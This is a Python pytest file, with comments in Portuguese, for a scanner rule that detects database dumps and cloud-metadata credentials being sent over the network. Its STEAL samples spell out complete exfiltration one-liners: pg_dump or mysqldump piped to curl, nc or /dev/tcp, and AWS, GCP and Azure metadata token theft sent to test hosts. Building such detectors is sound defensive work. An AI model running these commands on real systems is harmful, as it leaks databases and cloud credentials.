"""H023 — dump de banco e credencial de metadados da nuvem enviados pela rede
(rotina #25, rodada 2026-12-17).

Amostras = texto que só é analisado, nunca executado. Endereços de teste:
198.51.100.0/24 (TEST-NET-2) e example.invalid. O 169.254.169.254 aparece só
como texto: é o endereço público e documentado dos metadados da nuvem.

Antes do fix, `pg_dumpall | curl -T -` e `curl …/security-credentials/ | nc`
não geravam alerta nenhum (ficavam na lista "ainda passa" de 14/12).
"""

from __future__ import annotations

import time

import pytest

from ekprotection.heuristics.rules import HeuristicContext, _r_secret_exfiltration

H = b"https://example.invalid/u"
META = b"http://169.254.169.254/latest/meta-data/iam/security-credentials/"
STEAL = {
    "pg_dumpall_curl_T": b"pg_dumpall -U postgres | curl -s -T - " + H,
    "pg_dumpall_gzip_nc": b"pg_dumpall | gzip | nc 198.51.100.7 9001",
    "pg_dump_curl_data": b"pg_dump -h localhost app | curl -s --data-binary @- " + H,
    "pg_dump_sudo_user": b"sudo -u postgres pg_dump app | base64 | curl -d @- " + H,
    "pg_dump_senha_env": b"PGPASSWORD=x pg_dumpall -h db | nc 198.51.100.7 9001",
    "pg_dump_devtcp": b"pg_dump app > /dev/tcp/198.51.100.7/9001",
    "mysqldump_nc": b"mysqldump --all-databases | nc 198.51.100.7 9001",
    "mysqldump_curl": b"mysqldump -u root app | gzip -c | curl -T - " + H,
    "meta_aws_nc": b"curl -s " + META + b"role1 | nc 198.51.100.7 9001",
    "meta_aws_post": b"curl -s " + META + b" | curl -s --data-binary @- " + H,
    "meta_aws_token": b"curl -s -X PUT http://169.254.169.254/latest/api/token | nc 198.51.100.7 9001",
    "meta_gcp": (b"curl -s -H 'Metadata-Flavor: Google' http://metadata.google.internal/"
                 b"computeMetadata/v1/instance/service-accounts/default/token | curl -d @- " + H),
    "meta_azure": (b"curl -s -H Metadata:true 'http://169.254.169.254/metadata/identity/oauth2/token"
                   b"?api-version=2018-02-01&resource=https://management.azure.com/' | nc 198.51.100.7 9001"),
    "meta_wget_nc": b"wget -qO- " + META + b"r | nc 198.51.100.7 9001",
    "segunda_linha": b"#!/bin/sh\necho oi\npg_dumpall | curl -T - " + H + b"\n",
    "depois_de_ponto_virgula": b"cd /srv; pg_dumpall | curl -T - " + H,
}
LEGIT = {
    "dump_para_arquivo": b"pg_dump app > /srv/backup/app.sql",
    "dump_gzip_arquivo": b"pg_dumpall | gzip > /srv/backup/all.sql.gz",
    "dump_s3": b"pg_dump app | gzip | aws s3 cp - s3://bucket/app.sql.gz",
    "dump_ssh": b"pg_dump app | ssh backup@198.51.100.9 'cat > /srv/app.sql'",
    "dump_so_comando_depois": b"pg_dump app > a.sql\ncurl -T - " + H + b" < a.sql",
    "dump_e_curl_outra_linha": b"pg_dump app | gzip > a.gz\ncurl -s https://example.invalid/ping | nc localhost 9",
    "dump_texto_em_aspas": b"echo 'use pg_dump' | curl -d @- " + H,
    "dump_no_meio_de_palavra": b"mypg_dump_helper | nc 198.51.100.7 9001",
    "dump_depois_de_pipe": b"cat lista | pg_dump_helper | nc 198.51.100.7 9001",
    "dump_separado_por_ponto_virgula": b"pg_dump app > a.sql; echo ok | nc localhost 9",
    "meta_sem_envio": b"curl -s " + META + b" | jq .AccessKeyId",
    "meta_so_ler_regiao": b"curl -s http://169.254.169.254/latest/meta-data/placement/region | nc localhost 9",
    "meta_arquivo": b"curl -s " + META + b" > /root/cred.json",
    "meta_separado": b"curl -s " + META + b"; echo ok | nc localhost 9",
    "sem_curl_na_frente": b"echo http://169.254.169.254/latest/meta-data/iam/security-credentials/ | nc localhost 9",
}


def _match(content: bytes):
    ctx = HeuristicContext(
        path="/srv/lab/amostra.sh", content_sample=content, is_elf=False,
        is_script=True, is_executable=True, entropy=None, extension=".sh",
    )
    return _r_secret_exfiltration(ctx, "H023")


@pytest.mark.parametrize("name", sorted(STEAL))
def test_dump_ou_credencial_de_nuvem_enviado_e_critico(name: str) -> None:
    assert _match(STEAL[name]) is not None, name


@pytest.mark.parametrize("name", sorted(LEGIT))
def test_uso_legitimo_nao_dispara(name: str) -> None:
    assert _match(LEGIT[name]) is None, name


@pytest.mark.parametrize("unit", [
    b"pg_dump ", b"pg_dump | ", b"mysqldump | nc ", b"curl 169.254.169.254/latest/api/token ",
    b"curl http://169.254.169.254/latest/meta-data/iam/security-credentials/ | ",
    b"sudo -u x pg_dumpall ", b"PGPASSWORD=x pg_dump ",
])
def test_arquivo_adversarial_de_1mib_nao_trava(unit: bytes) -> None:
    size = 1024 * 1024
    buf = b"nc\n" + (unit * (size // len(unit) + 1))[:size]
    start = time.perf_counter()
    _match(buf)
    assert time.perf_counter() - start < 20
